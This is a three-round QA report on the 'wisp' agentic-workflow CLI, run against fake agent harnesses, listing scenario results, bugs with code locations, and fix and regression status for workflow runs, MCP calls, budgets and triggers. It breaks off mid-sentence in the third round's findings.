# Agentic-workflow scenarios (QA, 2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at commit 512a88c4, port 4970, `HOME=/tmp/wf1/home`, every `WISP_*_BIN` set to
`wisp-fake-agent`, `WISP_GH_BIN` set to `wisp-fake-gh`, `env -i`). The repo for each scenario is `/tmp/wf1/repo` (git, one
`math.js`). The fake agent's answer was driven with `FAKE_CREW_BLOCK_FILE` (an extra `output` block), `FAKE_GATE` (hold a step
running) and `FAKE_SAY` (`APPROVE` for reviews, `MET` for goal judges). `w` is the clean-env wrapper `/tmp/wf1/w`.

| # | Scenario | Result |
|---|----------|--------|
| 1 | Declare `fix → test → review` in `.wisp/wisp.yml`, `wisp plan`, `wisp apply`, `wisp run fix-and-review issue=123 --wait`, read each step | **FAIL**: steps ran in an empty scratch folder; results not shown |
| 2 | Fan-out: `list` (output schema) → `foreach` per file → `sum` | PASS (with `--project`) |
| 3 | Compare agents: `matrix: { agent: [claude, codex] }` then a judge; the `two-ways` starter | **GAP**: the judge only gets text; it can't see either try's code |
| 4 | `if:` on a failed count, `retries`, `optional`, `budget`, `concurrency` | **FAIL**: a budget-cut run ends `done`, exit 0 |
| 5 | Agent in its own task: `workflows_run` (spec) over the task's MCP, `workflows_status`, `workflows_edit` (skip, change, add), `workflows_stop` | PASS, with a race: status right after run is a 404 |
| 6 | Starter by name, `wisp export workflow`, change the YAML, `wisp plan` shows the diff | **GAP**: no per-workflow export, the plan diff is cut off |
| 7 | A trigger runs a workflow with the event's data; a workflow's own `on: { trigger }` | **GAP**: no input mapping; `on:` is accepted and does nothing |
| 8 | Factory: build → checks (fails once) → review (APPROVE), `loop: { max: 2 }` | PASS with `--factory itr` before the prompt; **FAIL** after it |
| 9 | Goal (judge) on a workflow step; a step that schedules a follow-up later | PASS (goal); **GAP** (no way to wait or schedule inside a workflow) |
| 10 | Errors: a cycle, an unknown step, a bad expression, an unknown agent, a step's harness missing, wisp restarted mid-run | **FAIL**: a run cut by a restart can't be retried; `wisp rerun` on it sends a bare prompt |

## Status (fix/wf-r1, fix/wf-r2)

| Finding | Status |
|---|---|
| 1 `wisp run` ignores the folder | fixed: steps run where `wisp run` is run (`-C` too), unless `--project` or the workflow names one |
| 2 a cut run can't be picked back up; `rerun` sends a bare prompt | fixed (fix/wf-r2): `workflows edit <run> --retry <step>` picks a cut run back up with its steps' outputs; `wisp rerun <run task>` runs the workflow again |
| 3 a budget-cut run ends `done` | fixed: a required step the budget left out fails the run; the budget shows as set |
| 4 status right after run is a 404 | fixed: `starting` |
| 5 `--factory NAME` after the prompt | fixed (in #1170: a regression of the QA stack) |
| 6 `${{ }}` in agent/model | fixed: filled in at start, checked at apply |
| 7 agent names unchecked for `--spec`/matrix | open (needs the same check `apply` runs) |
| 8 matrix results carry no task/branch | open |
| 9 steps edit the repo in place | open (design: shared tree vs a worktree per step) |
| 10 no step outputs in the CLI | fixed (fix/wf-r2): `run --wait` shows what each step said, `--json` prints the run, `status --json` has each step's `out` |
| 11 trigger event → inputs | fixed: `${{ inputs.event }}` needs no declaration; documented |
| 12 `on: { trigger }` accepted, never runs | open |
| 13 misspelled inputs, extra words dropped | fixed: refused |
| 14–18 | open (low) |

## Findings

1. **bug, high**: `wisp run <workflow>` and `workflows_run` from the user's MCP ignore the folder they are run from.
   `cd /tmp/wf1/repo && w run fix-and-review issue=123 --wait` → every step's cwd is
   `~/.wisp/scratch/<id>` (empty), the repo is untouched, exit 0 `done`. `-C /tmp/wf1/repo` is ignored silently too; only
   `--project /tmp/wf1/repo` works. Expected: the cwd's project, as `wisp "task"` uses it (`scripted::in_project`).
   Code: `crates/wisp/src/tasks_cli.rs:598` (`project = o.project.clone()`, no cwd fallback);
   `plugins/workflows/host/src/run.rs:784`.
2. **bug, high**: `wisp rerun <workflow-run-id>` reruns the held parent as an ordinary task: the agent gets the prompt
   `Run the workflow workflow: a, b` and does the work itself, with no workflow. Repro: start a run, restart wisp
   (`state stopped`, note "run it again"), then `w workflows edit <id> --retry a` → `no workflow run … here (it ended before
   wisp last started: run it again)` exit 1, and `w rerun <id>` → a new claude task with that prompt. Expected: rerun
   starts the workflow again (same spec, inputs, project), or refuses. A run from an ad-hoc `--spec` has no name to "run
   again" with. Code: `crates/wisp/src/tasks_cli.rs` rerun path; `plugins/workflows/host/src/edit.rs:115`.
3. **bug, med**: a budget that skips required steps still ends the run `done`, and `--wait` exits 0.
   `cond` (budget `{ usd: 0.025 }`) → `– late1 the run's budget ($0.03) is spent`, `– late2 …`, `done`, `exit=0`. A script
   can't tell that half the workflow never ran. Expected: a distinct end state (e.g. `stopped: budget`) and a non-zero
   exit. The reason also rounds `$0.025` to `$0.03`.
4. **bug, med**: `workflows status` right after `workflows run` says the run doesn't exist. 3/3 tries:
   `id=$(w workflows run --spec '{"tasks":{"a":{"prompt":"gate gz z"}}}' --json | …); w workflows status $id` →
   `✗ no workflow run <id>`, exit 1; a second later it answers. The agent path (`workflows_run` then
   `workflows_status`) hits this. Code: `plugins/workflows/host/src/run.rs:868` (the ext is written after `run` returns).
5. **bug, med**: `--factory NAME` after the prompt becomes words of the prompt.
   `w "REVIEWME make add correct" --factory itr --wait` → a plain task titled `REVIEWME make add correct --factory itr`,
   no factory. `w --factory itr "REVIEWME make add correct"` runs the factory (2 rounds, approved), and
   `w "…" --agent codex` works too. Code: the launch-flag parsing in `crates/wisp/src/args.rs` (optional-value flag).
6. **bug, med**: `${{ … }}` in a step's non-prompt fields isn't filled in or checked. `agent: "${{ matrix.a }}"` with
   `matrix: { a: [nosuch] }` validates, then makes 3 tasks (retries 2) whose agent is literally `${{ matrix.a }}`
   (`no harness ${{ matrix.a }}`). `model: "${{ inputs.m }}"` validates with no input `m`. Only a matrix key named `agent`,
   `model`, `effort`, `mode` or `on` sets the field. Expected: interpolate those fields, or refuse an expression there at
   apply. Code: `plugins/workflows/core/src/lib.rs:170-181` and the checks at `:60-82`.
7. **bug, low**: agent names are checked at `apply` but not at `workflows run --spec` / `workflows_run`, and never in
   `matrix: { agent: [...] }`. `w workflows run --spec '{"tasks":{"a":{"prompt":"x","agent":"nosuchagent"}}}'` starts.
   `validate -f mx.yml` with `matrix: { agent: [nosuch] }` passes. Each failed try is left as a task in Review.
8. **missing feature, med**: matrix results carry no task or folder. With `two-ways` (`worktree: true`), `pick` gets
   `[{"matrix":{…},"output":{status,summary,text…},"state":"done"}]`, with no task id, worktree path, branch or diff, so the
   judge can't compare code. A one-run step's output does carry `task`. Code: `plugins/workflows/core/src/lib.rs:247`.
9. **UX gap, med**: workflow steps edit the repo in place, unlike a task. `--project /tmp/wf1/repo` → `fix`, `each[1..3]` and
   both `try[agent=…]` ran in `/tmp/wf1/repo` itself, at the same time (no concurrency limit by default). A plain
   `w "task"` in the same repo gets its own worktree. Expected: the same default as a task (own worktree in a git
   repo), or a warning when steps that run in parallel share a folder. Code: `child_args` `worktree: n.worktree`
   (`run.rs:195`).
10. **UX gap, med**: the CLI never shows what a step returned. `run --wait` prints `✓ fix` and so on.
    `workflows status` (text) shows only id/state/agent. Its help says "each step's state and output", and `--json`
    has `said` (the hero title) but no `output`. `w run fix-and-review … --wait --json` ignores `--json` and prints text.
11. **UX gap, med**: a trigger can't map its event to a workflow's inputs. `trigger { on: manual, workflow:
    fix-and-review }` fired with `--payload '{"issue":"42"}'` runs `Fix issue 0`. The workflow has to read
    `${{ inputs.event.payload.issue }}` and declare `inputs: { event: {} }`, or apply refuses with ``inputs.event.payload.issue` names
    no input``. That makes it unusable by hand (`wisp run triaged issue=42`). Neither README says so. Expected: a `with:` /
    `inputs:` map on the trigger.
12. **UX gap, med**: a workflow's `on: { trigger: on-label }` is accepted. Apply even checks that the trigger exists. But
    firing the trigger never runs the workflow (README lists it under "Not yet"). Expected: refuse or warn at apply.
13. **UX gap, low**: unknown inputs and stray words are dropped silently.
    `w run fix-and-review isue=9 please be careful --wait` → exit 0, `issue` keeps its default `0`, and the words go
    nowhere. Expected: `unknown input isue (inputs: issue)`. Code: `tasks_cli.rs:588-596` (`rest` unused for a workflow).
14. **UX gap, low**: `.wisp/wisp.yml` without `wisp: 1` works with `wisp plan` and `wisp apply`. The same file with
    `wisp validate -f`, `wisp diff -f` or `wisp apply -f` → `not a wisp formula (a formula starts with wisp: 1)`.
15. **UX gap, low**: the `wisp plan` change line is cut before the change. The line
    `tasks/review/prompt: "REVIEWME the fix for ${{ inputs.issue }}" → "REVIEW…` hides the edit (`REVIEWME carefully`).
16. **missing feature, low**: you can't export one workflow (`wisp export workflow/compare` and `export workflow compare` →
    `no kind …`). You can't copy a starter into your own file either: `starters` has no `--export`/YAML, and its list
    doesn't show the inputs a starter needs (`two-ways needs change=…` shows only when it runs).
17. **missing feature, low**: a workflow can't wait or schedule (no `delay`/`at` step, no `later` step), and a step can't
    go to a crew member (StepSpec has no `crew`). A follow-up "in 1h" has to come from the agent calling `later_add`.
18. **UX gap, low**: assorted small issues.
    - A run from `--spec` without `--name` says `Started the workflow workflow`.
    - `foreach` ids are 1-based (`each[1]`) but `${{ index }}` is 0-based.
    - A step stopped by `workflows stop` shows `failed`.
    - The parent row lists agent `claude` though it never ran one.
    - `wisp factory list` says `(none)` while `factory names` lists `default`.
    - A step's `text` output holds the whole raw answer, wisp-block fence included.
    - A step whose goal judge stalls fails the run at once, while its task waits on the user.

## Passed

- Validation catches cycles, unknown `needs`, a truncated expression, reading a step you don't need, and an unknown
  declared trigger.
- `if:` with and without `${{ }}`.
- `retries` (3 attempts) and `optional`.
- `concurrency: 1`.
- `foreach` over an `output` list, and the output-schema ask.
- `workflows edit` (skip a running step, change a waiting one, add one).
- `workflows stop` kills the step.
- Restart marks the run `stopped` with a note.
- The agent path runs steps in the lead's worktree with its mode capped.
- Goal judges on a step: the next step waits for `MET`.
- Factory loop: checks fail → back to build → round 2 → APPROVE.
- `wisp wait <run>` waits for the run and exits 1 on a failed one.
- `wisp ls --workflow <name>` lists the steps with `step of … · started by trigger:…`.

## Round 2 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 82e5b29b, port 4972, `HOME=/tmp/wf2/home`, `env -i`). Every `WISP_*_BIN` is set to
`wisp-fake-agent`, except grok: the server's `WISP_GROK_BIN` points at a missing file, so grok plays a harness that isn't
installed. `WISP_GH_BIN` is `wisp-fake-gh`. Repos: `/tmp/wf2/repo` (its `.wisp/wisp.yml` declares `release-check`, `tiny`,
`ci-fail`, `ci-slow`, crew `ada` and trigger `kick`) and `/tmp/wf2/repo2`. `FAKE_CREW_BLOCK_FILE` adds an `output` block to every
answer. `w` is `/tmp/wf2/w`.

| # | Persona → scenario | Result |
|---|--------------------|--------|
| 1 | Release manager: `release-check` with inputs, an `output` schema, `if:` both ways, an `optional` step with `retries: 1` on a harness that isn't installed, `run --wait --json` in CI (exit 0 done, 1 failed) | PASS (a `{}` input default leaks into prompts, see 9) |
| 2 | CI script: `w run ci-slow --wait --timeout 3s`; `workflows stop` while `run --wait` waits | **FAIL**: `--timeout` ignored; `--wait` never returns on a stopped run |
| 3 | User in their own harness: `wisp mcp` over stdio in the repo, then `workflows_list/run/status/edit` (add to an ended run)/`starters/set/remove`; unknown input, unknown name | **FAIL**: steps run in empty scratch folders, not the repo |
| 4 | Regression: restart cuts `ci-slow`, then `workflows edit <run> --retry a`, then `wisp rerun <run>`; `rerun` of `release-check` keeps `version=2.0` | PASS |
| 5 | Workflows as code: edit a prompt → `plan` shows it → `apply` → `export workflow` → delete a workflow → `apply --prune`; then delete a step and an `if:` | **FAIL**: a removed step or field never goes away |
| 6 | Two repos each declare a workflow `tiny` | **FAIL**: repo2's steps merge into repo1's `tiny` without a word |
| 7 | Team: crew `ada` wakes on `workflow.ended` (`if: event.payload.workflow == 'tiny'`), trigger `kick` (manual) runs `tiny`, `wisp trigger fire kick`, `wisp crew assign ada …` | PASS, with a GAP: the trigger's run and ada's job both run in scratch folders |
| 8 | Step `goal:` (judge says MET), `timeout: 1` on a gated step, `${{ }}` reading missing fields, `factory:` on a step | PASS (timeout kills the step at about 60 s, `it ran past its timeout`), with GAPs (see 8, 13) |
| 9 | Starter `audit focus=perf --wait` | **GAP**: `map` left out the `areas` its schema requires, nothing was checked, and the run ended `done` with exit 0 |
| 10 | Follow-up on a run: `wisp reply <run task> "now also check the docs"` | **FAIL**: an agent runs on the held parent and does the workflow itself |
| 11 | Fan-out: `foreach` over 3 files, `--project /tmp/wf2/repo` | GAP (round 1 #9 still open): all 3 run in the repo itself, with no worktree |
| 12 | Error paths: `--spec` with an unknown input, a `|` filter, `if` naming an unknown step, a truncated `if`; `budget` 0.005; misspelled input; `wisp wait` on stopped and failed runs | PASS (each refused with a clear reason, exit 1; budget-cut run `failed`; `wait` exits 1) |

Round-1 fixes re-checked: #1 (`wisp run` uses the cwd), #2 (retry and rerun), #3 (budget), #4 (status right after a
run), #10 (`--wait` shows outputs, `--json`), #11 (trigger event without a declaration) and #13 (unknown input refused) all
hold. Still open: #7 (`agent: "${{ inputs.ag }}"` with `ag=nosuch` starts, and `workflows set` accepts `agent: nosuchagent`),
#9 (steps edit in place), #16 (`export workflow --include starters` still leaves starters out, and `starters` doesn't list
inputs).

### Status (fix/wf-r3)

| Finding | Status |
|---|---|
| 1 apply can't remove a step or field | fixed: a workflow is applied whole (`KindInfo::whole`); its written defaults are no change |
| 2 `run --wait` never returns on a stopped run | fixed: stopped ends it, exit 1 |
| 3 `run --wait --timeout` ignored | fixed: exit 124 |
| 4 MCP `workflows_run` ignores `wisp mcp`'s folder | fixed |
| 5 `wisp reply <run task>` runs an agent on it | fixed: refused, pointing at edit/stop/rerun |
| 11 `workflows remove nosuch` ok | fixed: no workflow named … |
| 6–10, 12, 13 | open |

### Findings (round 2)

1. **bug, high**: `wisp apply` merges a workflow into the saved one, so a removed step or field is never removed.
   In `repo/.wisp/wisp.yml`, deleting step `b` from `tiny` gives `w plan` → `0 to change, 5 unchanged`, and `apply` →
   `nothing to change`. `w run tiny --wait` still runs `✓ b`. Deleting `if: "${{ … failed > 0 }}"` from
   `release-check.fix` does the same: `workflows list --json` and `w export workflow` still show the `if`. The same goes
   for a removed input, `optional`, `retries` or an `output` schema property. Expected: the formula is the whole
   workflow, and plan shows `tasks/b: {…} → —`. Code: `plugins/resources/core/src/plan.rs:9` (`merge`: "objects merge key
   by key"). The workflow kind (`plugins/workflows/host/src/lib.rs:303`) needs `tasks`, `inputs` and each step replaced
   whole, or the plan has to diff against the declared spec.
2. **bug, high**: `wisp run <workflow> --wait` never returns when the run is stopped by `workflows stop` or a restart.
   `w run ci-slow --wait --json &` then `w workflows stop <id>` gives `state stopped`, and the waiter was still running 10 s
   later (and 7 min later in the first try). `wisp wait <id>` exits 1 on the same run. Code: `crates/wisp/src/tasks_cli.rs:656`
   (`attach::until` matches only `"done" | "failed"`).
3. **bug, med**: `wisp run <workflow> --wait --timeout 3s` ignores `--timeout`. A gated run was still waiting at 25 s, with no
   124 exit. The recipe path reads it (`:719`, `scripted::wait_limit`); the workflow path never does (`:655`). A CI job hangs
   until the job limit.
4. **bug, med**: `workflows_run` from the user's own harness (`wisp mcp` started in `/tmp/wf2/repo`) ignores that folder.
   `tiny` ran `a` in `~/.wisp/scratch/01a23163e0c6…` and `b` in `~/.wisp/scratch/01a23163e0e9…`: two different empty
   folders, so even step-to-step edits are lost. The status says `"project": ""`. Round 1 #1 fixed this only for the CLI.
   `wisp mcp` sends `x-wisp-cwd` (`crates/wisp/src/client.rs:391`), but `RunArgs.cwd` is only filled by the CLI
   (`plugins/workflows/host/src/run.rs:834-840`). `wisp_launch` already defaults to the MCP server's folder (`mcp_tasks.rs:45`).
5. **bug, med**: replying to a workflow run's task runs an agent on the held parent.
   `w reply 01a23165852276… "now also check the docs"` → `✓ sent`, then claude ran twice in a scratch folder: first with the
   reply, then resumed with `Run the workflow tiny: a, b`. The task the README says "never runs an agent itself" now does the
   work itself, beside its steps. Expected: refuse, or point to `workflows edit --add` / `rerun`. The follow-up path for a
   task with `ext["wisp.workflows"]` and `held` needs a guard (`later` follow-ups go the same way).
6. **bug, med**: two repos that declare the same workflow name share one workflow, and steps from both merge together.
   `repo2/.wisp/wisp.yml` declares `tiny: { only }` → plan `~ workflow/tiny tasks/only: — → {…}` (no word that repo1
   declares it), and the saved `tiny` becomes `a, b, only`. repo1's `plan` still says `unchanged`, and its `w run tiny`
   runs `only`. Expected: refuse or warn when another formula owns the name (provenance), or scope names by project.
7. **UX gap, med**: a trigger or crew member declared in a repo's `.wisp/wisp.yml` gets no folder. `w trigger fire kick`
   ran `tiny`'s steps in `~/.wisp/scratch/…`, and so did ada's `workflow.ended` wake and `w crew assign ada "…"` from
   inside the repo. Expected: the declaring repo by default (`project:` / `cwd:`), or a plan warning. Code: the
   automations engine's `run_workflow` cwd (`plugins/automations/host/src/engine.rs:885`), and the crew kind
   (`plugins/crew/host/src/kind.rs`).
8. **UX gap, med**: a step that misses its `output` contract still passes.
   - The `audit` starter's `map` schema has `required: ["areas"]`. The answer had none, so `check` was skipped as
     `foreach … gave no items`, and the run ended `done`, exit 0. An audit that audited nothing passes CI.
   - A missing field read at run time becomes empty text: `deep ${{ tasks.build.output.nope.deeper }} and
     ${{ tasks.build.output.list[5] }}` reached codex as `deep  and `.
   - Expected: a missing `required` field fails the step (or retries it), or at least the run says why. A missing list is
     not the same as an empty one. The README lists schema checks under "Not yet", but nothing at run time shows it.
9. **UX gap, low**: required inputs are undocumented. `inputs: { version: {} }` reads as "no default", but it is a default
   of `{}`: `w run release-check --wait` ran `REVIEWME tag {}`. Only `null` (`version:` with nothing after it) means
   required (`run.rs:802`), and neither README says so.
10. **UX gap, low**: a CI script gets different JSON depending on how it asks.
    - `w run tiny --json` without `--wait` prints text (`◌ workflow tiny: <id>`), so the script has to grep the id.
      `workflows run --json` prints `{id, said}`.
    - `run --wait --json` prints the task's ext (`runs[]`, `now`, top-level `steps`), while `workflows status --json`
      prints the run itself.
11. **bug, low**: removing or saving a workflow by hand checks too little.
    - `w workflows remove nosuch` → `ok true`, exit 0 (MCP `workflows_remove` too).
    - `w workflows set --name mcpwf --tasks '{"a":{"agent":"nosuchagent",…}}'` is saved (`apply` would refuse it).
12. **UX gap, low**: assorted small issues.
    - A step whose harness isn't installed shows `✗ a  it ended error`; the reason (`/tmp/wf2/nogrok: not found`) is only
      in `out.summary`, and the step is retried anyway.
    - `wisp show <run task>` prints `▪ output (output: update wisp to see this)` for the `output` block on the current build.
    - `apply` warns `runs the workflow tiny by itself on manual (kick)` for a manual trigger.
    - In a crew wake on `workflow.ended`, `{event.summary}` is just `workflow.ended` (the run, its state and done/total
      are only in `payload`).
    - `Started the workflow agx (1 steps)`.
13. **missing feature, low**: no drift check or factory step in workflows as code.
    - `wisp plan` and `wisp diff` exit 0 when there are changes, so CI can't use them as a drift check (no
      `--detailed-exitcode`).
    - A step can't run through a factory: `factory: itr` is refused as an unknown field, alongside round 1 #17's missing
      `crew`.

Passed in round 2: `if:` true and false, with the skip reason; `optional` + `retries` (2 attempts, then the run goes on);
`needs` on an optional failed step; `concurrency`; `timeout` stops the agent process; a step `goal`; `--spec` expression
checks; `workflows_edit --add` on an ended run restarts it; `rerun` keeps inputs; plan shows a prompt change in full;
`apply --prune`; `export workflow`; crew wakes filtered by `if`; `wisp wait` on runs (exit 1 on stopped or failed).

## Round 3 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at 7ca48a3e, copied to `/tmp/wf3/bin/wisp`, port 4973, `HOME=/tmp/wf3/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent` except grok (missing file), and `WISP_GH_BIN` is `wisp-fake-gh`. The repo is
`/tmp/wf3/repo`. Its `.wisp/` holds the docs' example copied verbatim (`workflows.wisp.yml`) plus `qa`, `flow` and `edge`
formulas. `FAKE_CREW_BLOCK_FILE` adds an `output` block to every answer. `w` is `/tmp/wf3/w`. `amcp.py` posts
`tools/call` to `/api/mcp`, either as the task's agent (`x-wisp-token` + `x-wisp-session` from the run record's
`mcpConfig`) or as the user's `wisp mcp` (`x-wisp-cwd`). The fresh-home check used `/tmp/wf3/home2` on the same port, with
the first server stopped.

### Regression check

| Earlier finding | Now |
|---|---|
| R1 #1 `wisp run` ignores the folder | holds: steps ran in `/private/tmp/wf3/repo` |
| R1 #2 retry a cut run / `rerun` | holds: `workflows edit <run> --retry a` and `wisp rerun <run>` (`→ … (the workflow again)`) |
| R1 #3 budget-cut run ends `done` | holds: `cheap` (`budget 0.005`) → `– b the run's budget ($0.005) is spent`, `failed`, exit 1 |
| R1 #4 status right after run | holds: `state: starting` |
| R1 #5 `--factory` after the prompt | holds |
| R1 #6 `${{ }}` in agent | holds: `pick ag=nosuch` starts, and the step fails with `no harness nosuch` |
| R1 #10 step outputs in the CLI | holds |
| R1 #11 `inputs.event` without a declaration | holds (fired `kick` in the fresh home) |
| R1 #13 unknown input, stray words | holds: `tiny has no input isue`, and `takes name=value inputs, not "please"` (exit 2) |
| R2 #1 apply merges, so a removed step stays | holds: plan `tasks/b: {…} → —`, and `run tiny` runs `a` only |
| R2 #2 `--wait` never returns on stop | holds: `✗ a stopped`, `stopped`, exit 1 |
| R2 #3 `--timeout` ignored | holds: `still running after 3s`, exit 124 |
| **R2 #4 MCP `workflows_run` ignores `wisp mcp`'s folder** | **regressed, worse**: every call without `project` is refused (finding 1) |
| R2 #5 `wisp reply <run task>` runs an agent | holds: refused, pointing at edit, stop and rerun |
| R2 #11 `workflows remove nosuch` ok | holds: `no workflow named nosuch`, exit 1 |

Still open as listed: R1 #7, #8, #9, #12, #16 (the `starters` text list still hides inputs; `--json` shows them), #17,
#18, and R2 #6–#10, #12, #13.

### Scenarios

| # | Persona → scenario | Result |
|---|--------------------|--------|
| 1 | Newcomer: copy the docs' `release-check` YAML verbatim into `.wisp/workflows.wisp.yml`, then `validate`, `plan`, `apply`, `run` without `version`, `run version=2.1.0 --wait`, `workflows list`, `export workflows`, `ls --workflow`, `task history`. Again with failures: `triage` (`worktree`, `goal: green`, `retries: 1`) | PASS: every documented command works as written. `version` is required, the matrix runs, `notes` gets the matrix list, `triage` runs in 2 worktrees (1 retry), and the goal stall fails it with a clear reason |
| 2 | Agent in its own task: a gated lead (`gate lead1 …`), then over the agent MCP: `workflows_list`, `workflows_run` (spec with `output` + `needs`, then saved `tiny`), `workflows_status`, then `project` (refused). The lead's turn ends | PASS: steps run in the lead's worktree, and both runs' results arrive as the lead's next prompts (`wisp: the workflow agentrun ended done …`) |
| 3 | `/workflow audit the math file` typed as a task, and `/workflow` alone | PASS: the lead note says run `audit` with `focus: "the math file"`. `wisp "/workflow"` → `isn't a command`, exit 2 |
| 4 | Editing a running run (`gated`, concurrency 1, both steps gated): `--concurrency 2`, `--change` c's prompt, `--add d` needing c, `--add e` reading c without needing it, `--budget {"usd":0}`, then `--budget null` + `--retry c,d` | **FAIL**: `--budget null` does nothing (finding 2). The rest works: b starts at once, e is refused, and `{"usd":100}` + retry finishes the run |
| 5 | Outputs between steps: `list` (schema, a list of objects), `foreach` on it reading `${{ item.name }}`, `if:` and prompts reading `items[1].size` and `each.output[0]`, `foreach` over an input | **FAIL**: `[n]` indexing reads nothing (finding 3); a list input can't come from `wisp run k=v` (finding 6) |
| 6 | Two runs of `gated` (concurrency 1) at once; `ls --workflow`, `show <run task>`, `wisp stop <run task>` | PASS (stop gives `stopped`, and the other run goes on), with GAPs: both runs' `a` ran at once in the same repo (finding 8), and `show` says nothing of the steps (finding 7) |
| 7 | Every starter with its inputs (`audit`, `fix-failing-tests`, `two-ways change=…`, `explore-plan-build goal=…`, `migrate change=…`) | PASS (all `done`), with a GAP: in `explore-plan-build`, `plan` got `What exploring found: .` when `explore` ended with an `output` block (finding 9) |
| 8 | Export everything, then a FRESH home: `wisp export > all.yml`, then in `/tmp/wf3/home2` `plan -f` / `apply -f --yes`, compare `workflows list --json`, `plan -f` again, run `release-check`, `trigger fire kick` | PASS: 11 resources, the workflows are identical, the second plan shows `11 unchanged`, and both runs work |
| 9 | CI: `run --wait --json` when done, failed, timed out and refused; `run nosuchwf --wait --json` | **GAP**: the timeout prints text, not JSON (finding 10); refusals print text (CLI-wide) |
| 10 | Edge cases: a workflow named `nightly check`, then `révision` with a unicode/quote/`${{ }}` input, a 30 KB prompt, removing a workflow while it runs, then `rerun` | **FAIL**: `validate` passes a name `apply` refuses, and `wisp run "nightly check"` started an agent (findings 4, 5). Unicode and `${{` in inputs reach the agent literally; the 30 KB prompt is intact; the run whose workflow was removed finishes, and `rerun` works from its copy |
| 11 | CLI user: `wisp workflows run --name ci-slow` / `--name flow --inputs '{"files":[…]}'` from inside the repo | **FAIL**: steps run in empty scratch folders (finding 1) |

### Status (fix/wf-r4)

| Finding | Status |
|---|---|
| 1 user's `workflows_run` not in their folder (MCP refused `cwd`; CLI verb) | fixed: `cwd` declared on the tool; `wisp workflows run` sends the folder |
| 2 `--budget null` a no-op | fixed: a given null is kept and clears the budget |
| 3 `[n]` indexing reads nothing | fixed: `items[1]` reads as `items.1` |
| 4 `validate` passes a name `apply` refuses | fixed: the plan and `validate` say so |
| 9 an `output` block loses `.text` | fixed: an object output keeps the answer's text |
| 10 `--json` timeout prints text; no top-level `id` | fixed |
| 5–8, 11 | open |

### Findings (round 3)

1. **bug, high (regression of R2 #4, and a path it missed)**: neither the user's MCP `workflows_run` nor the CLI's
   `wisp workflows run` runs in the user's folder.
   - **MCP**: `wisp mcp` / HTTP with `x-wisp-cwd: /tmp/wf3/repo`, then `workflows_run {"name":"tiny"}` →
     `wisp: workflows_run has no field cwd: it takes name, spec, inputs, project, task, notify` (isError). It is refused on
     every call that leaves out `project`, which is the usual call. `{"name":"tiny","project":"/tmp/wf3/repo"}` works.
     - Cause: `plugins/mcp/host/src/run.rs:72` adds `cwd` to the args. `unknown_field`
       (`plugins/mcp/core/src/generated.rs:133`) then refuses it, because `workflows.run`'s ArgSpec (the TS
       `RUN_TS`/`RunArgs`, `plugins/workflows/api/src/lib.rs:138`) doesn't list `cwd`.
     - Round 2's fix had no test that went through the MCP route.
   - **CLI verb**: in `/tmp/wf3/repo`, `w workflows run --name ci-slow` → status `"project": ""`, and `ls` shows
     `no project`. `w workflows run --name flow --inputs '{"files":["g1","g2","g3"]}'` ran `fin[1..3]` in three different
     `~/.wisp/scratch/01a2317729…` folders. Only `wisp run <name>` sends the folder. The generic plugin-command path
     doesn't, so `RunArgs.cwd` (`plugins/workflows/host/src/run.rs:839`) is never set.
2. **bug, med**: `budget: null` (documented "null: none") never clears a run's budget.
   - CLI: `w workflows edit <run> --budget '{"usd":5}'` then `--budget null` gives `said Done: .` (an empty "Done:"), and
     status `budget` stays `5`. MCP `workflows_edit {"id":…,"budget":null}` does the same.
   - On a run its `{"usd":0}` budget cut, `--budget null --retry c,d` → `Done: retrying c, d`, then c and d are skipped
     again at once (`budget 0`). `--budget null` alone on that ended run → `that gives the ended run nothing to do`.
   - Cause: `EditArgs.budget: Option<Value>` with `#[serde(default)]` (`plugins/workflows/api/src/lib.rs:208`) turns JSON
     `null` into `None`, so `limits` (`core/src/edit.rs:176`) never sees the null. It needs `Option<Option<Value>>` (or
     `deserialize_with`), the same pattern as `change`'s "null clears one".
3. **bug, med**: `[n]` indexing in expressions is accepted, then silently reads nothing.
   - `flow` with `if: "${{ tasks.list.output.items[1].size > 3 }}"` passes `validate`/`apply`. The output held
     `items[1].size = 5` (the `foreach` sent `check zé size 5`), yet the run said `– big if: … was false`.
   - `if: "${{ tasks.each.output[0].output.ok }}"` → false too.
   - In a prompt, `a=${{ …items[1].size }} b=${{ …items.1.size }} c=${{ …items[1] }}` reached the agent as `a= b=5 c=`.
   - GitHub Actions users write `[0]`, so this will be common. Round 2's `list[5]` "missing field" was this bug.
   - Cause: the lexer takes `[]` as part of a path (`plugins/workflows/api/src/expr.rs:60`), but `path()` (`:84`) splits on
     `.` only and looks up the key `items[1]`. Expected: `[n]` works the same as `.n`, or `check` refuses it.
4. **bug, low**: `wisp validate` passes a workflow name that `apply` refuses.
   - `.wisp/edge.wisp.yml` with `"nightly check":` → `validate` says `✓ 15 resources … (wisp: 1)`.
   - `apply --yes` → `✗ workflow/nightly check: a workflow's name is letters, digits, - _ . … (nothing was changed (2
     undone))`. The whole apply rolls back, including the 3 good workflows beside it. `plan` doesn't warn either.
   - The name rule lives only in the host (`plugins/workflows/host/src/lib.rs:80`), not in the checks that `validate`/`plan` run.
5. **UX gap, med**: `wisp run <a workflow name with a space or typo'd into two words>` starts an agent instead of
   saying there is no such workflow.
   - `w run "nightly check" --wait` (one argv) → `◌ launched: run nightly check`, exit 0: the agent was asked to "run
     nightly check".
   - `w run "nosuch thing" --json` and `w run nosuch thing` launched agents too.
   - A one-word typo is refused (`no declared task, recipe or workflow named révision …`, exit 2).
   - For a CI script that calls `wisp run "<name>" --wait`, a typo starts a real agent in the repo and exits 0. This may
     be the decided `<verb> <plain words>` = prompt routing. If so, at least a single quoted argv should be checked as
     a name.
6. **UX gap, low**: a list or object input can't be passed from `wisp run`. `inputs: { files: [f1, f2] }` and
   `w run flow 'files=["g1","g2","g3"]' --wait` → `✗ fin foreach: ${{ inputs.files }} gave a text, not a list`, and the run
   fails. Only `wisp workflows run --inputs '{"files":[…]}'` gives a list, and that path runs in scratch (finding 1).
   Expected: a value that parses as JSON (or matches the default's type) is taken as JSON.
7. **UX gap, low**: `wisp show <run task>` says nothing about the run: `◌ deleteme (workflow) [review] <id>` and the
   `ran with …` line, with no steps, states or results. You need `wisp workflows status <id>`, which prints raw fields
   (`held true`, `notify true`, `phases` empty) and a steps table with no `why`, so a failed step's reason isn't shown.
8. **missing feature, low**: there's no limit across runs. Two `wisp run gated` (each `concurrency: 1`) ran both
